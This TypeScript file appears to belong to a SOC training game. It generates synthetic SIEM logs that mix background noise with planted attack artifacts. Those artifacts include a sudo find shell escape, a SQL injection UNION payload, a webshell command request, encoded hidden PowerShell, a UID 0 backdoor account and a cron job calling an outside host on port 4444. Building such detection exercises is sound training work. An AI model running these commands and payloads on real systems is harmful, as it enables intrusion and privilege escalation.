/**
 * CYBER//ZERO SIEM Log & Noise Generator
 * Produces deterministic, realistic event streams (150-200 lines)
 * with 95% realistic system background noise and targeted attack artifacts.
 */

export interface SiemLogEntry {
  id: string;
  timestamp: string;
  source: 'AUTH' | 'CRON' | 'SYSTEM' | 'SECURITY';
  level: 'INFO' | 'WARN' | 'CRIT';
  message: string;
  raw: string;
  isTargetArtifact?: boolean;
}

const LINUX_NOISE_TEMPLATES: {
  source: 'AUTH' | 'CRON' | 'SYSTEM' | 'SECURITY';
  level: 'INFO' | 'WARN';
  msg: (idx: number) => string;
}[] = [
  { source: 'CRON', level: 'INFO', msg: (i) => `(root) CMD (cd / && run-parts --report /etc/cron.hourly #${i})` },
  { source: 'CRON', level: 'INFO', msg: () => `(system) CMD (test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily ))` },
  { source: 'SYSTEM', level: 'INFO', msg: (i) => `systemd[1]: Starting Daily apt download activities... #${i}` },
  { source: 'SYSTEM', level: 'INFO', msg: () => `systemd[1]: apt-daily.service: Deactivated successfully.` },
  { source: 'SYSTEM', level: 'INFO', msg: (i) => `kernel: [${1000 + i * 14}.2014] TCP: request_sock_TCP: Possible SYN flooding on port 80. Sending cookies.` },
  { source: 'SYSTEM', level: 'WARN', msg: (i) => `smartd[820]: Device: /dev/sda, [ATA] temperature 3${i % 8} Celsius` },
  { source: 'AUTH', level: 'INFO', msg: (i) => `sshd[${1200 + i}]: Connection closed by 10.0.4.${20 + (i % 50)} port ${34000 + i} [preauth]` },
  { source: 'AUTH', level: 'INFO', msg: (i) => `sshd[${1300 + i}]: Received disconnect from 10.0.4.${20 + (i % 50)} port ${34000 + i}:11: Normal Shutdown` },
  { source: 'AUTH', level: 'INFO', msg: () => `sudo: pam_unix(sudo:session): session opened for user monitoring(uid=0) by (uid=1005)` },
  { source: 'AUTH', level: 'INFO', msg: () => `sudo: pam_unix(sudo:session): session closed for user monitoring` },
  { source: 'SYSTEM', level: 'INFO', msg: () => `systemd-journald[412]: Runtime Journal (/run/log/journal/sys) is 8.0M, max 128.0M, 120.0M free.` }
];

const WINDOWS_NOISE_TEMPLATES: {
  source: 'AUTH' | 'CRON' | 'SYSTEM' | 'SECURITY';
  level: 'INFO' | 'WARN';
  msg: (idx: number) => string;
}[] = [
  { source: 'SECURITY', level: 'INFO', msg: (i) => `Microsoft-Windows-Security-Auditing: Event ID 4624: An account was successfully logged on. Account Name: DWM-${i}` },
  { source: 'SECURITY', level: 'INFO', msg: () => `Microsoft-Windows-Security-Auditing: Event ID 4672: Special privileges assigned to new logon.` },
  { source: 'SECURITY', level: 'INFO', msg: (i) => `Microsoft-Windows-Security-Auditing: Event ID 4634: An account was logged off. Logon ID: 0x3E${i}` },
  { source: 'SYSTEM', level: 'INFO', msg: () => `Service Control Manager: Event ID 7036: The Background Intelligent Transfer Service service entered the running state.` },
  { source: 'SYSTEM', level: 'INFO', msg: () => `Service Control Manager: Event ID 7036: The Windows Update service entered the stopped state.` },
  { source: 'SYSTEM', level: 'WARN', msg: (i) => `Microsoft-Windows-Kernel-General: Event ID 16: The access history in hive \\SystemRoot\\System32\\Config\\SAM was cleared (${i}).` },
  { source: 'SECURITY', level: 'INFO', msg: (i) => `Microsoft-Windows-Security-Auditing: Event ID 4688: A new process has been created. Process: svchost.exe (PID ${2100 + i})` }
];

function formatChronologicalTimestamp(baseHour: number, index: number): string {
  const totalSeconds = index * 20;
  const hour = baseHour + Math.floor(totalSeconds / 3600);
  const minute = Math.floor((totalSeconds % 3600) / 60);
  const second = totalSeconds % 60;
  return `2026-10-28 ${hour.toString().padStart(2, '0')}:${minute.toString().padStart(2, '0')}:${second.toString().padStart(2, '0')}`;
}

/**
 * Deterministic PRNG based on simple mulberry32.
 */
function pseudoRandom(seed: number) {
  let t = (seed += 0x6d2b79f5);
  t = Math.imul(t ^ (t >>> 15), t | 1);
  t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
  return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
}

/**
 * Generates an event stream of ~160 lines for a given case.
 */
export function generateCaseLogs(caseId: string): SiemLogEntry[] {
  const logs: SiemLogEntry[] = [];
  const baseHour = caseId === 'boss_fight_0' ? 3 : 1;
  const lowerCaseId = caseId.toLowerCase();
  const isWindowsCase = ['windows', 'powershell', 'sysmon', 'phishing', 'kerberoast', 'ad_'].some((kw) =>
    lowerCaseId.includes(kw)
  );
  const noiseTemplates = isWindowsCase ? WINDOWS_NOISE_TEMPLATES : LINUX_NOISE_TEMPLATES;

  // Seed for reproducibility
  let seed = 42;
  if (caseId === 'case_linux_suid_cron') seed = 1337;
  if (caseId === 'case_windows_registry_persistence') seed = 7045;
  if (caseId === 'case_web_sqli_webshell') seed = 8080;
  if (caseId === 'case_phishing_email_powershell') seed = 9044;
  if (caseId === 'case_ssh_cron_persistence') seed = 2205;
  if (caseId === 'case_ad_kerberoasting') seed = 4769;

  // Attack artifacts to inject at specific intervals
  let targetArtifacts: { atIndex: number; entry: SiemLogEntry }[] = [];

  if (caseId === 'boss_fight_0') {
    targetArtifacts = [
      {
        atIndex: 18,
        entry: {
          id: 'boss0_ioc_1',
          timestamp: '03:41:12',
          source: 'AUTH',
          level: 'CRIT',
          message: 'sshd[1420]: Accepted publickey for developer from 198.51.100.23 port 44211 ssh2',
          raw: '[03:41:12] sshd[1420]: Accepted publickey for developer from 198.51.100.23 port 44211 ssh2',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 45,
        entry: {
          id: 'boss0_ioc_2',
          timestamp: '03:42:05',
          source: 'AUTH',
          level: 'CRIT',
          message: 'sudo: developer : TTY=pts/0 ; PWD=/home/developer ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh \\;',
          raw: '[03:42:05] sudo: developer : TTY=pts/0 ; PWD=/home/developer ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh \\;',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 82,
        entry: {
          id: 'boss0_ioc_3',
          timestamp: '03:43:01',
          source: 'CRON',
          level: 'WARN',
          message: 'crontab[2104]: (root) REPLACE (root) - crontab updated by root',
          raw: '[03:43:01] crontab[2104]: (root) REPLACE (root)',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 110,
        entry: {
          id: 'boss0_ioc_4',
          timestamp: '03:43:10',
          source: 'SYSTEM',
          level: 'CRIT',
          message: "chmod: changing permissions of '/usr/local/bin/backup_agent' to 4755 (SUID root)",
          raw: "[03:43:10] chmod: changing permissions of '/usr/local/bin/backup_agent' to 4755 (SUID root)",
          isTargetArtifact: true
        }
      }
    ];
  } else if (caseId === 'case_linux_suid_cron') {
    targetArtifacts = [
      {
        atIndex: 12,
        entry: {
          id: 'c1_ioc_1',
          timestamp: '01:12:04',
          source: 'AUTH',
          level: 'CRIT',
          message: 'sshd[4401]: Accepted password for backup_svc from 185.220.101.5 port 55102 ssh2',
          raw: 'Oct 28 01:12:04 prod-db sshd[4401]: Accepted password for backup_svc from 185.220.101.5 port 55102 ssh2',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 38,
        entry: {
          id: 'c1_ioc_2',
          timestamp: '01:12:15',
          source: 'AUTH',
          level: 'WARN',
          message: 'sudo: pam_unix(sudo:auth): authentication failure; logname=backup_svc uid=1002 euid=0 tty=/dev/pts/0',
          raw: 'Oct 28 01:12:15 prod-db sudo: pam_unix(sudo:auth): authentication failure; logname=backup_svc uid=1002 euid=0 tty=/dev/pts/0',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 72,
        entry: {
          id: 'c1_ioc_3',
          timestamp: '01:14:22',
          source: 'AUTH',
          level: 'CRIT',
          message: 'su[4510]: Successful su for root by backup_svc',
          raw: 'Oct 28 01:14:22 prod-db su[4510]: Successful su for root by backup_svc',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 95,
        entry: {
          id: 'c1_ioc_4',
          timestamp: '01:14:40',
          source: 'SYSTEM',
          level: 'CRIT',
          message: 'useradd[4555]: new user: name=dark_admin, UID=0, GID=0, home=/root, shell=/bin/bash',
          raw: 'Oct 28 01:14:40 prod-db useradd[4555]: new user: name=dark_admin, UID=0, GID=0, home=/root, shell=/bin/bash',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 125,
        entry: {
          id: 'c1_ioc_5',
          timestamp: '01:15:00',
          source: 'CRON',
          level: 'WARN',
          message: 'CRON[4602]: (root) CMD (/tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1)',
          raw: 'Oct 28 01:15:00 prod-db CRON[4602]: (root) CMD (/tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1)',
          isTargetArtifact: true
        }
      }
    ];
  } else if (caseId === 'case_windows_registry_persistence') {
    targetArtifacts = [
      {
        atIndex: 25,
        entry: {
          id: 'c2_ioc_1',
          timestamp: '01:14:02',
          source: 'SECURITY',
          level: 'WARN',
          message: 'Excel.exe executed suspicious macro spawn: powershell.exe -WindowStyle Hidden -Enc aQB3AHIA...',
          raw: 'Log Name: Security, Process: EXCEL.EXE spawned powershell.exe with encoded arguments',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 65,
        entry: {
          id: 'c2_ioc_2',
          timestamp: '01:15:22',
          source: 'SYSTEM',
          level: 'CRIT',
          message: 'Service Control Manager Event ID 7045: A new service was installed (WindowsDefenderUpdateAgent_Helper, C:\\Users\\Public\\updater_helper.exe)',
          raw: `Log Name: System, Event ID: 7045, Service: WindowsDefenderUpdateAgent_Helper, File: C:\\Users\\Public\\updater_helper.exe --silent --svc`,
          isTargetArtifact: true
        }
      },
      {
        atIndex: 105,
        entry: {
          id: 'c2_ioc_3',
          timestamp: '01:16:10',
          source: 'SYSTEM',
          level: 'WARN',
          message: 'Registry Key Modified: HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\WinUpdateAgent',
          raw: 'Registry HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinUpdateAgent pointing to powershell.exe',
          isTargetArtifact: true
        }
      }
    ];
  } else if (caseId === 'case_web_sqli_webshell') {
    targetArtifacts = [
      {
        atIndex: 22,
        entry: {
          id: 'c3_ioc_1',
          timestamp: '14:05:44',
          source: 'SYSTEM',
          level: 'CRIT',
          message: "nginx[2210]: 203.0.113.77 \"GET /api/v1/products?id=1' UNION SELECT 1,table_name,3 FROM information_schema.tables-- HTTP/1.1\" 200 3890 \"sqlmap/1.7.2\"",
          raw: "nginx_access.log: 203.0.113.77 - GET /api/v1/products?id=1' UNION SELECT 1,table_name,3 FROM information_schema.tables-- 200 OK",
          isTargetArtifact: true
        }
      },
      {
        atIndex: 58,
        entry: {
          id: 'c3_ioc_2',
          timestamp: '14:06:12',
          source: 'SECURITY',
          level: 'WARN',
          message: 'nginx[2210]: 203.0.113.77 "POST /api/v1/upload HTTP/1.1" 200 94 "curl/8.4.0"',
          raw: 'nginx_access.log: 203.0.113.77 - POST /api/v1/upload HTTP/1.1 200 OK (curl/8.4.0)',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 92,
        entry: {
          id: 'c3_ioc_3',
          timestamp: '14:06:30',
          source: 'SECURITY',
          level: 'CRIT',
          message: 'nginx[2210]: 203.0.113.77 "GET /uploads/cache_img.php?cmd=id HTTP/1.1" 200 68 "curl/8.4.0"',
          raw: 'nginx_access.log: 203.0.113.77 - GET /uploads/cache_img.php?cmd=id HTTP/1.1 200 OK',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 118,
        entry: {
          id: 'c3_ioc_4',
          timestamp: '14:06:30',
          source: 'SYSTEM',
          level: 'CRIT',
          message: 'php-fpm[4815]: [pool www] child 4815 executed shell_exec() from /var/www/html/uploads/cache_img.php (uid=33 www-data)',
          raw: 'php_fpm_error.log: NOTICE [pool www] child 4815 executed shell_exec() from /var/www/html/uploads/cache_img.php (uid=33 www-data)',
          isTargetArtifact: true
        }
      }
    ];
  } else if (caseId === 'case_phishing_email_powershell') {
    targetArtifacts = [
      {
        atIndex: 20,
        entry: {
          id: 'c4_ioc_1',
          timestamp: '06:14:02',
          source: 'SECURITY',
          level: 'WARN',
          message: 'MailGateway: spf=fail (sender IP is 198.51.100.88) smtp.mailfrom=bounce@mail-verify-corp.ru; dmarc=fail header.from=target.corp',
          raw: 'mx.target.corp: Received from mail.mail-verify-corp.ru (198.51.100.88) spf=fail dmarc=fail Return-Path=<bounce@mail-verify-corp.ru>',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 64,
        entry: {
          id: 'c4_ioc_2',
          timestamp: '06:16:11',
          source: 'SECURITY',
          level: 'CRIT',
          message: 'Sysmon Event ID 1: ParentImage=WINWORD.EXE -> Image=powershell.exe -NoP -W Hidden -Enc aQBlAHgAIAAoAEkAVwBSACAALQBVAHIAaQAg...',
          raw: 'Microsoft-Windows-Sysmon/Operational EventID 1: WINWORD.EXE spawned powershell.exe -NoP -W Hidden -Enc aQBlAHgAIAAoAEkAVwBSACAALQBVAHIAaQAg...',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 108,
        entry: {
          id: 'c4_ioc_3',
          timestamp: '06:16:12',
          source: 'SECURITY',
          level: 'CRIT',
          message: 'Sysmon Event ID 3: powershell.exe (10.20.4.14) -> DestinationHostname=cdn-update-sync.ru DestinationPort=443',
          raw: 'Microsoft-Windows-Sysmon/Operational EventID 3: Network connection detected powershell.exe -> cdn-update-sync.ru:443',
          isTargetArtifact: true
        }
      }
    ];
  } else if (caseId === 'case_ssh_cron_persistence') {
    targetArtifacts = [
      {
        atIndex: 14,
        entry: {
          id: 'c5_ioc_1',
          timestamp: '02:14:05',
          source: 'AUTH',
          level: 'WARN',
          message: 'sshd[8102]: message repeated 14 times: [ Failed password for deploy_bot from 198.51.100.64 port 51904 ssh2 ]',
          raw: 'Oct 28 02:14:05 prod-bastion-01 sshd[8102]: Failed password for deploy_bot from 198.51.100.64 port 51904 ssh2 (repeated 14 times)',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 34,
        entry: {
          id: 'c5_ioc_2',
          timestamp: '02:14:19',
          source: 'AUTH',
          level: 'CRIT',
          message: 'sshd[8119]: Accepted password for deploy_bot from 198.51.100.64 port 51922 ssh2',
          raw: 'Oct 28 02:14:19 prod-bastion-01 sshd[8119]: Accepted password for deploy_bot from 198.51.100.64 port 51922 ssh2',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 76,
        entry: {
          id: 'c5_ioc_3',
          timestamp: '02:15:18',
          source: 'SECURITY',
          level: 'CRIT',
          message: 'auditd[612]: SYSCALL arch=c000003e syscall=openat path=/home/deploy_bot/.ssh/authorized_keys uid=1008 comm="tee" key="ssh_keys"',
          raw: 'auditd: write to /home/deploy_bot/.ssh/authorized_keys (ops-recovery@198.51.100.64)',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 118,
        entry: {
          id: 'c5_ioc_4',
          timestamp: '02:20:01',
          source: 'CRON',
          level: 'CRIT',
          message: 'CRON[8290]: (root) CMD (/etc/cron.d/sys-telemetry -> /var/tmp/.metric_sync 198.51.100.64:4444)',
          raw: 'CRON[8290]: (root) CMD (/etc/cron.d/sys-telemetry -> /var/tmp/.metric_sync 198.51.100.64:4444)',
          isTargetArtifact: true
        }
      }
    ];
  } else if (caseId === 'case_ad_kerberoasting') {
    targetArtifacts = [
      {
        atIndex: 16,
        entry: {
          id: 'c6_ioc_1',
          timestamp: '04:11:08',
          source: 'SECURITY',
          level: 'INFO',
          message: 'Microsoft-Windows-Security-Auditing: Event ID 4624: LogonType=3 TargetUserName=j.miller@CORP.LOCAL IpAddress=10.20.15.42',
          raw: 'DC01.CORP.LOCAL Security Event ID 4624: LogonType=3 Account=j.miller@CORP.LOCAL SourceIP=10.20.15.42',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 48,
        entry: {
          id: 'c6_ioc_2',
          timestamp: '04:12:31',
          source: 'SECURITY',
          level: 'CRIT',
          message: 'Microsoft-Windows-Security-Auditing: Event ID 4769: ServiceName=MSSQLSvc/sql01.corp.local:1433 TargetAccount=svc_mssql ClientAddress=::ffff:10.20.15.42 TicketEncryptionType=0x17',
          raw: 'DC01.CORP.LOCAL Security Event ID 4769: Account=j.miller@CORP.LOCAL ServiceName=MSSQLSvc/sql01.corp.local:1433 TargetAccount=svc_mssql ClientAddress=10.20.15.42 TicketEncryptionType=0x17',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 88,
        entry: {
          id: 'c6_ioc_3',
          timestamp: '04:12:34',
          source: 'SECURITY',
          level: 'WARN',
          message: 'Microsoft-Windows-Security-Auditing: Event ID 4769: Bulk TGS requests anomaly from 10.20.15.42 (TicketEncryptionType=0x17 RC4-HMAC)',
          raw: 'DC01.CORP.LOCAL Security Event ID 4769: Kerberos TGS anomaly from 10.20.15.42 using RC4 (0x17)',
          isTargetArtifact: true
        }
      },
      {
        atIndex: 124,
        entry: {
          id: 'c6_ioc_4',
          timestamp: '04:18:45',
          source: 'SECURITY',
          level: 'CRIT',
          message: 'Microsoft-Windows-Security-Auditing: Event ID 4672: Special privileges assigned to new logon. SubjectUserName=svc_mssql (SeDebugPrivilege)',
          raw: 'DC01.CORP.LOCAL Security Event ID 4672: Special privileges assigned to svc_mssql',
          isTargetArtifact: true
        }
      }
    ];
  }

  const targetMap = new Map<number, SiemLogEntry>();
  targetArtifacts.forEach((item) => targetMap.set(item.atIndex, item.entry));

  const totalLines = 160;
  for (let i = 0; i < totalLines; i++) {
    const timeStr = formatChronologicalTimestamp(baseHour, i);

    if (targetMap.has(i)) {
      const artifact = targetMap.get(i)!;
      const normalizedRaw = artifact.raw.replace(/^(?:\[[^\]]+\]\s*|Oct\s+\d+\s+\d{2}:\d{2}:\d{2}\s+)/, '');
      logs.push({
        ...artifact,
        timestamp: timeStr,
        raw: `[${timeStr}] ${normalizedRaw}`
      });
      continue;
    }

    const rnd = pseudoRandom(seed + i * 17);
    const tmpl = noiseTemplates[Math.floor(rnd * noiseTemplates.length)];
    const msg = tmpl.msg(i);

    logs.push({
      id: `log_${caseId}_${i}`,
      timestamp: timeStr,
      source: tmpl.source,
      level: tmpl.level,
      message: msg,
      raw: `[${timeStr}] ${tmpl.source} [${tmpl.level}]: ${msg}`,
      isTargetArtifact: false
    });
  }

  return logs;
}

/**
 * Filter options for SIEM viewer.
 */
export interface SiemFilterOptions {
  searchQuery?: string;
  sourceFilter?: 'ALL' | 'AUTH' | 'CRON' | 'SYSTEM' | 'SECURITY';
  levelFilter?: 'ALL' | 'WARN_CRIT';
}

const MAX_SIEM_REGEX_LENGTH = 128;

/**
 * Filters SIEM log entries based on search query, source, and level.
 */
export function filterSiemLogs(logs: SiemLogEntry[], options: SiemFilterOptions): SiemLogEntry[] {
  const { searchQuery = '', sourceFilter = 'ALL', levelFilter = 'ALL' } = options;
  const q = searchQuery.trim().toLowerCase();

  let searchRegex: RegExp | null = null;
  if (q && q.length <= MAX_SIEM_REGEX_LENGTH) {
    const hasNestedQuantifiers = /(\([^)]*[+*][^)]*\)[+*?{])|([+*?]\s*[+*?{])/.test(q);
    if (!hasNestedQuantifiers) {
      try {
        searchRegex = new RegExp(q, 'i');
      } catch {
        searchRegex = null;
      }
    }
  }

  return logs.filter((entry) => {
    // Level filter
    if (levelFilter === 'WARN_CRIT') {
      if (entry.level !== 'WARN' && entry.level !== 'CRIT') return false;
    }

    // Source filter
    if (sourceFilter !== 'ALL') {
      if (entry.source !== sourceFilter) return false;
    }

    // Search query (pre-compiled safe regex or literal substring fallback)
    if (q) {
      if (searchRegex) {
        try {
          return searchRegex.test(entry.raw) || searchRegex.test(entry.message);
        } catch {
          return entry.raw.toLowerCase().includes(q) || entry.message.toLowerCase().includes(q);
        }
      }
      return entry.raw.toLowerCase().includes(q) || entry.message.toLowerCase().includes(q);
    }

    return true;
  });
}
